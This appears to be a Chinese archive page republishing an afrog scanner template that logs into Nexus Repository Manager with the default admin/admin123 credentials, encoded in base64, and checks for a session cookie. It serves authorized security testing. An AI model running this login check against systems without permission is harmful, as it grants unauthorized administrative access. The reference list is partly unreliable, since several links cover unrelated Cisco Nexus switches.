---
title: 'nexus-default-password: Nexus Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Nexus Default Password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/nexus-default-password.yaml
biupoc_url: https://poc.biu.life/ti/Gm1Yu2AK15d0JUF8-hoEp41YAfs0HL8WbOf81cHL_lVQU_4fXkZSouIlb-TY2F4lgPDkYaLf2wqVNA
references:
- https://help.sonatype.com/en/reset-the-admin-password.html
- https://www.router-switch.com/faq/cisco-nexus-9000-default-username-password.html
- https://community.cisco.com/t5/switching/nexus-password-recovery-for-default-admin-username/td-p/3938875
- https://stackoverflow.com/questions/36879595/cant-use-nexus-repository-manager-3-0-default-admin-user
- https://github.com/criteo-cookbooks/nexus3/issues/98
- https://www.cisco.com/c/en/us/td/docs/switches/datacenter/nexus9000/sw/6-x/fundamentals/configuration/guide/b_Cisco_Nexus_9000_Series_NX-OS_Fundamentals_Configuration_Guide/b_Cisco_Nexus_9000_Series_NX-OS_Fundamentals_Configuration_Guide_chapter_010.html
- https://uk.genuinemodules.com/what-are-the-default-cisco-nexus-credentials_a9347
- https://www.layer23-switch.com/blog/cisco-switch-default-password.html
- https://support.hpe.com/hpesc/public/docDisplay?docId=kc0113848en_us&docLocale=en_US
- https://www.declarativesystems.com/2025/03/11/reset-nexus-admin-password.html
---

# nexus-default-password: Nexus Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gm1Yu2AK15d0JUF8-hoEp41YAfs0HL8WbOf81cHL_lVQU_4fXkZSouIlb-TY2F4lgPDkYaLf2wqVNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nexus Default Password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

body="Nexus Repository Manager"

## PoC

```yaml
id: nexus-default-password

info:
  name: Nexus Default Password
  author: Soveless
  severity: high
  verified: true
  description: |-
    body="Nexus Repository Manager"
  reference:
    - https://www.tenable.com/plugins/nessus/105244
  tags: default-login,nexus
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /service/rapture/session
      headers:
        X-Nexus-UI: true
      body: username=YWRtaW4%3D&password=YWRtaW4xMjM%3D
    expression: response.status == 204 && response.raw_header.bcontains(b'NXSESSIONID')
expression: r0()
```

独立文件：[`pocs/2025/2025_nexus-default-password-nexus-default-password.yaml`](../../pocs/2025/2025_nexus-default-password-nexus-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/nexus-default-password.yaml
- https://help.sonatype.com/en/reset-the-admin-password.html
- https://www.router-switch.com/faq/cisco-nexus-9000-default-username-password.html
- https://community.cisco.com/t5/switching/nexus-password-recovery-for-default-admin-username/td-p/3938875
- https://stackoverflow.com/questions/36879595/cant-use-nexus-repository-manager-3-0-default-admin-user
- https://github.com/criteo-cookbooks/nexus3/issues/98
- https://www.cisco.com/c/en/us/td/docs/switches/datacenter/nexus9000/sw/6-x/fundamentals/configuration/guide/b_Cisco_Nexus_9000_Series_NX-OS_Fundamentals_Configuration_Guide/b_Cisco_Nexus_9000_Series_NX-OS_Fundamentals_Configuration_Guide_chapter_010.html
- https://uk.genuinemodules.com/what-are-the-default-cisco-nexus-credentials_a9347
- https://www.layer23-switch.com/blog/cisco-switch-default-password.html
- https://support.hpe.com/hpesc/public/docDisplay?docId=kc0113848en_us&docLocale=en_US
- https://www.declarativesystems.com/2025/03/11/reset-nexus-admin-password.html
